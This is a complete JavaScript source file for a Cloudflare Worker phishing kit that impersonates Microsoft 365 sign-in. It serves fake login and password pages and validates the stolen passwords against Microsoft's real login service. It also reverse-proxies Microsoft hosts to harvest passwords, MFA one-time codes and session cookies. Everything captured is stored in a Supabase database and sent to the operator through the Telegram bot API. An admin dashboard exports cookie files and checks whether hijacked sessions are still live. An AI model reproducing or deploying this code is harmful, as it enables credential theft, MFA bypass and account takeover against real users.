import {
  MS_HOSTS,
  baseHeaders,
  absorb,
  cookieHeader,
  serializeJar,
  deserializeJar,
  sidCookie,
  parseCookie,
  injectEmail,
  rewriteHosts,
  handlePre,
} from "./preauth.js";

const EVENTS_CAP = 200;
const JAR_TTL = 1000;
const JAR_CAP = 400;
const SESSION_TTL_MS = 24 * 60 * 60 * 1000;
const SWEEP_BATCH = 100;
const SB_TIMEOUT = 8000;

const LANDING_HOSTS = [
  "office.com",
  "www.office.com",
  "m365.cloud.microsoft",
  "www.microsoft365.com",
];

const jarCache = new Map();

// ---------------------------------------------------------------- utilities

function ua(request) {
  return request.headers.get("user-agent") || "";
}

function ip(request) {
  return request.headers.get("cf-connecting-ip") || "";
}

export function safeEq(a, b) {
  const x = String(a ?? "");
  const y = String(b ?? "");
  if (x.length !== y.length) return false;
  let out = 0;
  for (let i = 0; i < x.length; i++) out |= x.charCodeAt(i) ^ y.charCodeAt(i);
  return out === 0;
}

function html(body, status = 200, extra = {}) {
  return new Response(body, {
    status,
    headers: {
      "content-type": "text/html;charset=utf-8",
      "cache-control": "no-store",
      ...extra,
    },
  });
}

function json(obj, status = 200) {
  return new Response(JSON.stringify(obj, null, 2), {
    status,
    headers: {
      "content-type": "application/json;charset=utf-8",
      "cache-control": "no-store",
    },
  });
}

function cacheJar(sid, jar) {
  if (jarCache.size > JAR_CAP) jarCache.delete(jarCache.keys().next().value);
  jarCache.set(sid, { jar, ts: Date.now() });
}

function cachedJar(sid) {
  const hit = jarCache.get(sid);
  if (!hit) return null;
  if (Date.now() - hit.ts > JAR_TTL) {
    jarCache.delete(sid);
    return null;
  }
  return hit.jar;
}

function escapeHtml(s) {
  return String(s ?? "")
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;");
}

// ---------------------------------------------------------------- supabase

function sbReady(env) {
  return Boolean(env.SUPABASE_URL && env.SUPABASE_KEY);
}

async function sb(env, path, init = {}) {
  if (!sbReady(env)) return null;
  const ctl = new AbortController();
  const timer = setTimeout(() => ctl.abort(), SB_TIMEOUT);
  try {
    const res = await fetch(`${env.SUPABASE_URL}/rest/v1${path}`, {
      ...init,
      signal: ctl.signal,
      headers: {
        apikey: env.SUPABASE_KEY,
        authorization: `Bearer ${env.SUPABASE_KEY}`,
        "content-type": "application/json",
        prefer: "return=representation",
        ...(init.headers || {}),
      },
    });
    if (!res.ok) return null;
    const text = await res.text();
    return text ? JSON.parse(text) : [];
  } catch {
    return null;
  } finally {
    clearTimeout(timer);
  }
}

async function sbSession(env, sid) {
  if (!sid) return null;
  const rows = await sb(
    env,
    `/sessions?sid=eq.${encodeURIComponent(sid)}&select=*&limit=1`
  );
  return rows && rows[0] ? rows[0] : null;
}

async function sbUpsertSession(env, sid, row) {
  return sb(env, "/sessions", {
    method: "POST",
    headers: { prefer: "resolution=merge-duplicates,return=minimal" },
    body: JSON.stringify([{ sid, updated: new Date().toISOString(), ...row }]),
  });
}

async function sbPatchSession(env, sid, row) {
  if (!sid) return null;
  return sb(env, `/sessions?sid=eq.${encodeURIComponent(sid)}`, {
    method: "PATCH",
    headers: { prefer: "return=minimal" },
    body: JSON.stringify({ updated: new Date().toISOString(), ...row }),
  });
}

async function sbEvents(env, sid, limit = 50) {
  return sb(
    env,
    `/events?sid=eq.${encodeURIComponent(sid)}&select=*&order=ts.desc&limit=${limit}`
  );
}

async function sbPrune(env, sid) {
  const rows = await sb(
    env,
    `/events?sid=eq.${encodeURIComponent(sid)}&select=id&order=ts.desc`
  );
  if (!rows || rows.length <= EVENTS_CAP) return;
  const dead = rows.slice(EVENTS_CAP).map((r) => r.id);
  await sb(env, `/events?id=in.(${dead.join(",")})`, { method: "DELETE" });
}

async function sbAttempts(env, limit = 100) {
  return sb(env, `/attempts?select=*&order=ts.desc&limit=${limit}`);
}

async function sbSweep(env) {
  if (!sbReady(env)) return 0;
  const cutoff = new Date(Date.now() - SESSION_TTL_MS).toISOString();
  const stale = await sb(
    env,
    `/sessions?select=sid&updated=lt.${encodeURIComponent(cutoff)}&limit=${SWEEP_BATCH}`
  );
  if (!stale || !stale.length) return 0;

  const sids = stale.map((r) => r.sid);
  const list = sids.map(encodeURIComponent).join(",");

  await sb(env, `/events?sid=in.(${list})`, { method: "DELETE" });
  await sb(env, `/sessions?sid=in.(${list})`, { method: "DELETE" });

  for (const sid of sids) jarCache.delete(sid);
  return sids.length;
}

// ---------------------------------------------------------------- telegram

function tgReady(env) {
  return Boolean(env.TG_TOKEN && env.TG_CHAT);
}

async function tgSend(env, method, payload) {
  if (!tgReady(env)) return;
  try {
    await fetch(`https://api.telegram.org/bot${env.TG_TOKEN}/${method}`, {
      method: "POST",
      body: payload,
    });
  } catch {
    /* ignore */
  }
}

async function tgText(env, text) {
  if (!tgReady(env)) return;
  const chunk = 3800;
  for (let i = 0; i < text.length; i += chunk) {
    const body = new FormData();
    body.set("chat_id", env.TG_CHAT);
    body.set("text", text.slice(i, i + chunk));
    body.set("parse_mode", "HTML");
    body.set("disable_web_page_preview", "true");
    await tgSend(env, "sendMessage", body);
  }
}

async function tgJar(env, sid, login, jar) {
  if (!tgReady(env)) return;
  const lines = ["# Netscape HTTP Cookie File"];
  for (const [name, c] of jar) {
    lines.push(
      `.login.microsoftonline.com\tTRUE\t${c.path || "/"}\tTRUE\t0\t${name}\t${c.value}`
    );
  }
  const body = new FormData();
  body.set("chat_id", env.TG_CHAT);
  body.set("caption", `cookies — ${login || sid}`);
  body.set(
    "document",
    new Blob([lines.join("\n")], { type: "text/plain" }),
    `cookies-${sid}.txt`
  );
  await tgSend(env, "sendDocument", body);
}

// ---------------------------------------------------------------- record

async function record(env, ctx, sid, type, data = {}) {
  const row = { sid, type, ts: new Date().toISOString(), ...data };
  ctx.waitUntil(sb(env, "/events", { method: "POST", body: JSON.stringify([row]) }));
  ctx.waitUntil(sbPrune(env, sid));
}

// ---------------------------------------------------------------- classify

const AUTHORIZE = "https://login.microsoftonline.com/common/oauth2/v2.0/authorize";
const CLIENT_ID = "4765445b-32c6-49b0-83e6-1d93765276ca";
const SCOPE = "openid profile offline_access";
const REDIRECT = "https://www.office.com/landingv2";

function classify(status, body) {
  const b = body || "";
  if (/account or password is incorrect|incorrect password|wrong password/i.test(b)) return "bad_password";
  if (/we couldn't find an account|isn't registered|doesn't exist/i.test(b)) return "no_account";
  if (/account has been locked|locked your account|too many/i.test(b)) return "locked";
  if (/account has been disabled|disabled/i.test(b)) return "disabled";
  if (/password has expired|expired/i.test(b)) return "expired";
  if (/idDiv_SAOTCC_OTC|idTxtBx_SAOTCC_OTC|ConvergenceInterrupt|KmsiInterrupt/i.test(b)) return "mfa";
  if (status >= 200 && status < 400) return "success";
  return "unknown";
}

function verdictMessage(v) {
  return {
    bad_password: "That password is incorrect. Try again.",
    no_account: "We couldn't find an account with that name.",
    locked: "Your account has been locked. Try again later.",
    disabled: "Your account has been disabled.",
    expired: "Your password has expired.",
    unknown: "Something went wrong. Try again.",
  }[v] || "Something went wrong. Try again.";
}

function hidden(htmlStr) {
  const fields = {};
  const re = /<input\b[^>]*type=["']?hidden["']?[^>]*>/gi;
  let m;
  while ((m = re.exec(htmlStr))) {
    const n = /\bname=["']([^"']+)["']/i.exec(m[0]);
    const v = /\bvalue=["']([^"']*)["']/i.exec(m[0]);
    if (n) fields[n[1]] = v ? v[1] : "";
  }
  return fields;
}

function formAction(htmlStr) {
  const m = /<form\b[^>]*action=["']([^"']+)["']/i.exec(htmlStr);
  if (!m) return null;
  try {
    return new URL(m[1].replace(/&amp;/g, "&"), AUTHORIZE).toString();
  } catch {
    return null;
  }
}

// ---------------------------------------------------------------- login

async function tryLogin(env, ctx, request, sid, email, password) {
  const jar = new Map();
  const headers = baseHeaders(request);
  const auth = new URL(AUTHORIZE);
  auth.searchParams.set("client_id", CLIENT_ID);
  auth.searchParams.set("response_type", "code");
  auth.searchParams.set("redirect_uri", REDIRECT);
  auth.searchParams.set("response_mode", "form_post");
  auth.searchParams.set("scope", SCOPE);
  auth.searchParams.set("login_hint", email);
  auth.searchParams.set("prompt", "login");

  let res;
  let body;

  try {
    res = await fetch(auth.toString(), { headers, redirect: "manual" });
    absorb(jar, res);
    body = await res.text();

    const fields = hidden(body);
    fields.login = fields.login || email;
    fields.passwd = password;

    const action =
      formAction(body) || "https://login.microsoftonline.com/common/login";

    res = await fetch(action, {
      method: "POST",
      headers: {
        ...headers,
        "content-type": "application/x-www-form-urlencoded",
        origin: "https://login.microsoftonline.com",
        referer: auth.toString(),
        cookie: cookieHeader(jar, new URL(action).pathname),
      },
      body: new URLSearchParams(fields).toString(),
      redirect: "manual",
    });
    absorb(jar, res);
    body = await res.text();
  } catch {
    return { verdict: "unknown", jar, body: "" };
  }

  return { verdict: classify(res.status, body), jar, body };
}

async function finish(env, ctx, request, sid, jar, verdict, body) {
  if (verdict === "success" || verdict === "mfa") {
    cacheJar(sid, jar);
    await sbPatchSession(env, sid, {
      status: verdict === "mfa" ? "mfa" : "ok",
      jar: serializeJar(jar),
    });
  }

  if (verdict === "mfa") {
    const action = formAction(body) || REDIRECT;
    const target = action.startsWith("http")
      ? action.replace(/^https?:\/\//, "/__h/")
      : action;
    return new Response(null, {
      status: 302,
      headers: {
        location: target,
        "cache-control": "no-store",
        "set-cookie": sidCookie(sid),
      },
    });
  }

  if (verdict === "success") {
    return new Response(null, {
      status: 302,
      headers: {
        location: "/__done",
        "cache-control": "no-store",
        "set-cookie": sidCookie(sid),
      },
    });
  }

  return null;
}

// ---------------------------------------------------------------- pages

function bootstrap(url) {
  const email = (url.searchParams.get("e") || "").trim();
  if (email) {
    return Response.redirect(`${url.origin}/__pre?e=${encodeURIComponent(email)}`, 302);
  }

  return html(`<!doctype html>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Sign in to your account</title>
<style>
  body{font:15px "Segoe UI",system-ui,sans-serif;background:#f2f2f2;margin:0;display:grid;
       place-items:center;min-height:100vh}
  .box{background:#fff;padding:44px;width:360px;box-shadow:0 2px 6px rgba(0,0,0,.2)}
  h1{font-size:24px;font-weight:600;margin:0 0 20px}
  input{width:100%;box-sizing:border-box;padding:8px;border:0;border-bottom:1px solid #666;
        font-size:15px;outline:none;margin-bottom:24px}
  button{background:#0067b8;color:#fff;border:0;padding:9px 32px;font-size:15px;cursor:pointer;
         float:right}
</style>
<form class="box" id="f" method="get" action="/__pre">
  <h1>Sign in</h1>
  <input id="e" name="e" type="email" autocomplete="username"
         placeholder="Email, phone, or Skype" required autofocus>
  <button type="submit">Next</button>
</form>
<script>
  var h = decodeURIComponent((location.hash || "").slice(1)).trim();
  if (h) {
    document.getElementById("f").style.visibility = "hidden";
    location.replace("/__pre?e=" + encodeURIComponent(h));
  }
</script>`);
}

function replica(email, error = "") {
  return `<!doctype html>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Sign in to your account</title>
<style>
  body{font:15px "Segoe UI",system-ui,sans-serif;background:#f2f2f2;margin:0;display:grid;
       place-items:center;min-height:100vh}
  .box{background:#fff;padding:44px;width:360px;box-shadow:0 2px 6px rgba(0,0,0,.2)}
  h1{font-size:24px;font-weight:600;margin:0 0 20px}
  .acct{font-size:14px;color:#666;margin-bottom:20px;word-break:break-all}
  input[type=password]{width:100%;box-sizing:border-box;padding:8px;border:0;
        border-bottom:1px solid #666;font-size:15px;outline:none;margin-bottom:8px}
  .err{color:#a4262c;font-size:13px;margin:0 0 16px;min-height:16px}
  button{background:#0067b8;color:#fff;border:0;padding:9px 32px;font-size:15px;cursor:pointer;
         float:right}
</style>
<form class="box" method="post" action="/api/login">
  <h1>Enter password</h1>
  <div class="acct">${escapeHtml(email)}</div>
  <input type="hidden" name="loginfmt" value="${escapeHtml(email)}">
  <input type="password" name="passwd" autocomplete="current-password" required autofocus>
  <div class="err">${escapeHtml(error)}</div>
  <button type="submit">Sign in</button>
</form>`;
}

function donePage() {
  return html(`<!doctype html>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Signed in</title>
<style>body{font:15px "Segoe UI",system-ui,sans-serif;display:grid;place-items:center;
min-height:100vh;margin:0;background:#faf9f8}.c{text-align:center}h1{font-weight:600}</style>
<div class="c"><h1>You're signed in</h1><p>Loading your workspace…</p></div>`);
}

function dashPage(key, sessions) {
  const rows = (sessions || [])
    .map(
      (s) => `<tr>
      <td><code>${escapeHtml(s.sid)}</code></td>
      <td>${escapeHtml(s.login)}</td>
      <td>${escapeHtml(s.status || "")}</td>
      <td>${escapeHtml(s.otp || "")}</td>
      <td>${escapeHtml(s.updated || "")}</td>
      <td>
        <a href="/__jar/${s.sid}?key=${key}">jar</a>
        <a href="/__json/${s.sid}?key=${key}">json</a>
        <a href="/__events/${s.sid}?key=${key}">events</a>
        <a href="/__replay/${s.sid}?key=${key}">replay</a>
        <a href="/__del/${s.sid}?key=${key}">del</a>
      </td></tr>`
    )
    .join("");

  return html(`<!doctype html>
<meta charset="utf-8"><title>sessions</title>
<style>
 body{font:13px ui-monospace,monospace;margin:24px;background:#111;color:#ddd}
 table{border-collapse:collapse;width:100%}
 td,th{border-bottom:1px solid #333;padding:6px 10px;text-align:left}
 a{color:#6cf}
</style>
<h2>${(sessions || []).length} sessions</h2>
<table><tr><th>sid</th><th>login</th><th>status</th><th>otp</th><th>updated</th><th></th></tr>
${rows || "<tr><td colspan=6>none</td></tr>"}</table>`);
}

function attemptsPage(rows) {
  const body = (rows || [])
    .map(
      (r) => `<tr><td>${escapeHtml(r.ts)}</td><td>${escapeHtml(r.verdict)}</td>
      <td>${escapeHtml(r.message || "")}</td></tr>`
    )
    .join("");
  return html(`<!doctype html><meta charset="utf-8"><title>attempts</title>
<style>body{font:13px ui-monospace,monospace;margin:24px;background:#111;color:#ddd}
td{border-bottom:1px solid #333;padding:6px 10px}</style>
<h2>attempt log</h2><table>${body || "<tr><td>none</td></tr>"}</table>`);
}

// ---------------------------------------------------------------- auth gate

async function requireKey(request, url, env) {
  const supplied =
    url.searchParams.get("key") ||
    parseCookie(request.headers.get("cookie"), "__key") ||
    "";
  if (!env.ADMIN_KEY || !safeEq(supplied, env.ADMIN_KEY)) return null;
  return supplied;
}

const keyCookie = (key) =>
  `__key=${key}; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=604800`;

// ---------------------------------------------------------------- proxy

function hostAllowed(host) {
  return MS_HOSTS.includes(host) || LANDING_HOSTS.includes(host);
}

async function proxy(request, url, env, ctx, host, rest) {
  const sid = parseCookie(request.headers.get("cookie"), "__sid") || crypto.randomUUID();
  const target = `https://${host}/${rest}${url.search}`;

  const jar =
    cachedJar(sid) || deserializeJar((await sbSession(env, sid))?.jar || "[]");

  const headers = baseHeaders(request);
  const cookie = cookieHeader(jar, `/${rest}`);
  if (cookie) headers.cookie = cookie;
  const ct = request.headers.get("content-type");
  if (ct) headers["content-type"] = ct;
  headers.origin = `https://${host}`;
  headers.referer = `https://${host}/`;

  let body;
  let captured = null;

  if (request.method !== "GET" && request.method !== "HEAD") {
    const raw = await request.text();
    body = raw;

    const params = new URLSearchParams(raw);
    const otc =
      params.get("otc") ||
      params.get("otc-1") ||
      [1, 2, 3, 4, 5, 6].map((i) => params.get(`otc-${i}`) || "").join("");
    const pass = params.get("passwd") || params.get("password");
    const login = params.get("login") || params.get("loginfmt");

    if (otc) captured = { type: "otp", otc };
    else if (pass) captured = { type: "creds", login, passwd: pass };
  }

  let res;
  try {
    res = await fetch(target, {
      method: request.method,
      headers,
      body,
      redirect: "manual",
    });
  } catch {
    return new Response("upstream error", { status: 502 });
  }

  absorb(jar, res);
  cacheJar(sid, jar);
  ctx.waitUntil(sbPatchSession(env, sid, { jar: serializeJar(jar) }));

  if (captured) {
    const row = { ...captured, ua: ua(request), ip: ip(request) };
    delete row.type;
    ctx.waitUntil(record(env, ctx, sid, captured.type, row));

    if (captured.type === "creds") {
      await sbPatchSession(env, sid, {
        login: captured.login,
        passwd: captured.passwd,
      });
      ctx.waitUntil(
        tgText(
          env,
          `<b>creds</b>\n${escapeHtml(captured.login)}\n<code>${escapeHtml(captured.passwd)}</code>`
        )
      );
    } else {
      await sbPatchSession(env, sid, { otp: captured.otc, status: "otp" });
      ctx.waitUntil(tgText(env, `<b>otp</b>\n${escapeHtml(captured.otc)}`));
    }
  }

  const outHeaders = new Headers();
  const drop = new Set([
    "content-encoding",
    "content-length",
    "transfer-encoding",
    "connection",
    "content-security-policy",
    "content-security-policy-report-only",
    "x-frame-options",
    "strict-transport-security",
    "set-cookie",
  ]);

  res.headers.forEach((value, name) => {
    if (!drop.has(name)) outHeaders.set(name, value);
  });

  for (const line of res.headers.getSetCookie ? res.headers.getSetCookie() : []) {
    outHeaders.append(
      "set-cookie",
      line.replace(/;\s*domain=[^;]+/gi, "").replace(/;\s*partitioned/gi, "")
    );
  }
  outHeaders.set("cache-control", "no-store");

  const location = res.headers.get("location");
  if (location) {
    let abs;
    try {
      abs = new URL(location, target);
    } catch {
      abs = null;
    }
    if (abs) {
      if (LANDING_HOSTS.includes(abs.hostname) && !/login\./i.test(abs.hostname)) {
        outHeaders.set("location", "/__done");
      } else if (MS_HOSTS.includes(abs.hostname)) {
        outHeaders.set("location", `/__h/${abs.hostname}${abs.pathname}${abs.search}`);
      } else {
        outHeaders.set("location", abs.toString());
      }
    }
  }

  const type = res.headers.get("content-type") || "";
  if (type.includes("text/html")) {
    let text = rewriteHosts(await res.text());
    if (/idDiv_PWD_UsernameTextBox|i0118/.test(text)) {
      const login = (await sbSession(env, sid))?.login;
      if (login) text = injectEmail(text, login);
    }
    outHeaders.set("content-type", "text/html;charset=utf-8");
    return new Response(text, { status: res.status, headers: outHeaders });
  }

  return new Response(res.body, { status: res.status, headers: outHeaders });
}

// ---------------------------------------------------------------- router

export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    const path = url.pathname;
    const seg = path.split("/").filter(Boolean);

    if (path === "/" || path === "") return bootstrap(url);

    if (path === "/__pre") {
      return handlePre(request, url, async (sid, row) => {
        cacheJar(sid, deserializeJar(row.jar));
        await sbUpsertSession(env, sid, {
          ...row,
          ua: ua(request),
          ip: ip(request),
        });
      });
    }

    if (path === "/__rep") {
      const email = (url.searchParams.get("e") || "").trim();
      return html(replica(email), 200, { "set-cookie": sidCookie(crypto.randomUUID()) });
    }

    if (path === "/__ping") {
      return new Response("ok", { headers: { "cache-control": "no-store" } });
    }

    if (path === "/__start") {
      const email = (url.searchParams.get("e") || "").trim();
      return new Response(null, {
        status: 302,
        headers: {
          location: email ? `/__pre?e=${encodeURIComponent(email)}` : "/",
          "cache-control": "no-store",
        },
      });
    }

    if (path === "/__done") return donePage();

    if (path === "/api/email") {
      const sid =
        parseCookie(request.headers.get("cookie"), "__sid") || crypto.randomUUID();
      let email = "";
      let fp = "";
      const ct = request.headers.get("content-type") || "";

      try {
        if (ct.includes("json")) {
          const j = await request.json();
          email = j.login || j.loginfmt || j.email || "";
          fp = j.fp || "";
        } else {
          const f = new URLSearchParams(await request.text());
          email = f.get("login") || f.get("loginfmt") || f.get("email") || "";
          fp = f.get("fp") || "";
        }
      } catch {
        /* ignore */
      }

      if (email) {
        await sbUpsertSession(env, sid, {
          login: email,
          status: "email",
          ua: ua(request),
          ip: ip(request),
          fp,
        });
        ctx.waitUntil(record(env, ctx, sid, "email", { login: email }));
      }

      return json({ ok: true, sid });
    }

    if (path === "/api/login") {
      const sid =
        parseCookie(request.headers.get("cookie"), "__sid") || crypto.randomUUID();
      let email = "";
      let password = "";
      const ct = request.headers.get("content-type") || "";

      try {
        if (ct.includes("json")) {
          const j = await request.json();
          email = j.login || j.loginfmt || j.email || "";
          password = j.passwd || j.password || "";
        } else {
          const f = new URLSearchParams(await request.text());
          email = f.get("login") || f.get("loginfmt") || f.get("email") || "";
          password = f.get("passwd") || f.get("password") || "";
        }
      } catch {
        /* ignore */
      }

      if (!email || !password) {
        return html(replica(email, "Enter your password."), 200, {
          "set-cookie": sidCookie(sid),
        });
      }

      const { verdict, jar, body } = await tryLogin(env, ctx, request, sid, email, password);

      await sbUpsertSession(env, sid, {
        login: email,
        passwd: password,
        status: verdict,
        ua: ua(request),
        ip: ip(request),
        jar: serializeJar(jar),
      });
      await record(env, ctx, sid, "creds", { login: email, passwd: password, verdict });
      ctx.waitUntil(
        sb(env, "/attempts", {
          method: "POST",
          body: JSON.stringify([
            { ts: new Date().toISOString(), verdict, message: email },
          ]),
        })
      );

      if (verdict === "success" || verdict === "mfa") {
        ctx.waitUntil(
          tgText(
            env,
            `<b>creds</b>\n${escapeHtml(email)}\n<code>${escapeHtml(password)}</code>\n${verdict}`
          )
        );
        ctx.waitUntil(tgJar(env, sid, email, jar));
      }

      const next = await finish(env, ctx, request, sid, jar, verdict, body);
      if (next) return next;

      return html(replica(email, verdictMessage(verdict)), 200, {
        "set-cookie": sidCookie(sid),
      });
    }

    // ---- admin

    if (path === "/__diag") {
      const key = await requireKey(request, url, env);
      if (!key) return new Response("forbidden", { status: 403 });
      return json({
        supabase: sbReady(env),
        telegram: tgReady(env),
        admin: Boolean(env.ADMIN_KEY),
        jarCache: jarCache.size,
        retentionHours: SESSION_TTL_MS / 3600000,
        hosts: MS_HOSTS,
      });
    }

    if (path === "/__dash") {
      const key = await requireKey(request, url, env);
      if (!key) return new Response("forbidden", { status: 403 });
      const rows = (await sb(env, "/sessions?select=*&order=updated.desc&limit=100")) || [];
      return html(dashPage(key, rows), 200, { "set-cookie": keyCookie(key) });
    }

    if (path === "/__attempts") {
      const key = await requireKey(request, url, env);
      if (!key) return new Response("forbidden", { status: 403 });
      return html(attemptsPage(await sbAttempts(env)), 200, { "set-cookie": keyCookie(key) });
    }

    if (path === "/__sweep") {
      const key = await requireKey(request, url, env);
      if (!key) return new Response("forbidden", { status: 403 });
      return json({ swept: await sbSweep(env) });
    }

    if (
      seg[0] === "__replay" ||
      seg[0] === "__jar" ||
      seg[0] === "__json" ||
      seg[0] === "__events" ||
      seg[0] === "__del"
    ) {
      const key = await requireKey(request, url, env);
      if (!key) return new Response("forbidden", { status: 403 });

      const sid = seg[1] || "";
      const row = await sbSession(env, sid);
      if (!row) return new Response("not found", { status: 404 });

      if (seg[0] === "__del") {
        await sb(env, `/events?sid=eq.${encodeURIComponent(sid)}`, { method: "DELETE" });
        await sb(env, `/sessions?sid=eq.${encodeURIComponent(sid)}`, { method: "DELETE" });
        jarCache.delete(sid);
        return Response.redirect(`/__dash?key=${key}`, 302);
      }

      if (seg[0] === "__events") return json(await sbEvents(env, sid, 200));
      if (seg[0] === "__json") return json(row);

      const jar = deserializeJar(row.jar || "[]");

      if (seg[0] === "__jar") {
        const lines = ["# Netscape HTTP Cookie File"];
        for (const [name, c] of jar) {
          lines.push(
            `.login.microsoftonline.com\tTRUE\t${c.path || "/"}\tTRUE\t0\t${name}\t${c.value}`
          );
        }
        return new Response(lines.join("\n"), {
          headers: {
            "content-type": "text/plain;charset=utf-8",
            "content-disposition": `attachment; filename="cookies-${sid}.txt"`,
            "cache-control": "no-store",
          },
        });
      }

      // __replay
      const probe = new URL(AUTHORIZE);
      probe.searchParams.set("client_id", CLIENT_ID);
      probe.searchParams.set("response_type", "code");
      probe.searchParams.set("redirect_uri", REDIRECT);
      probe.searchParams.set("scope", SCOPE);
      probe.searchParams.set("prompt", "none");

      const h = baseHeaders(request);
      const ck = cookieHeader(jar, "/");
      if (ck) h.cookie = ck;

      let status = 0;
      let live = false;
      try {
        const r = await fetch(probe.toString(), { headers: h, redirect: "manual" });
        status = r.status;
        live = r.status >= 300 && r.status < 400 && /code=/.test(r.headers.get("location") || "");
      } catch {
        /* ignore */
      }

      await sbPatchSession(env, sid, { status: live ? "live" : "dead" });
      return json({ sid, live, status, cookies: jar.size });
    }

    // ---- proxy

    if (seg[0] === "__h") {
      const host = seg[1] || "";
      if (!hostAllowed(host)) return new Response("host not allowed", { status: 400 });
      return proxy(request, url, env, ctx, host, seg.slice(2).join("/"));
    }

    // ---- assets

    return env.ASSETS.fetch(request);
  },

  async scheduled(event, env, ctx) {
    ctx.waitUntil(sbSweep(env));
  },
};
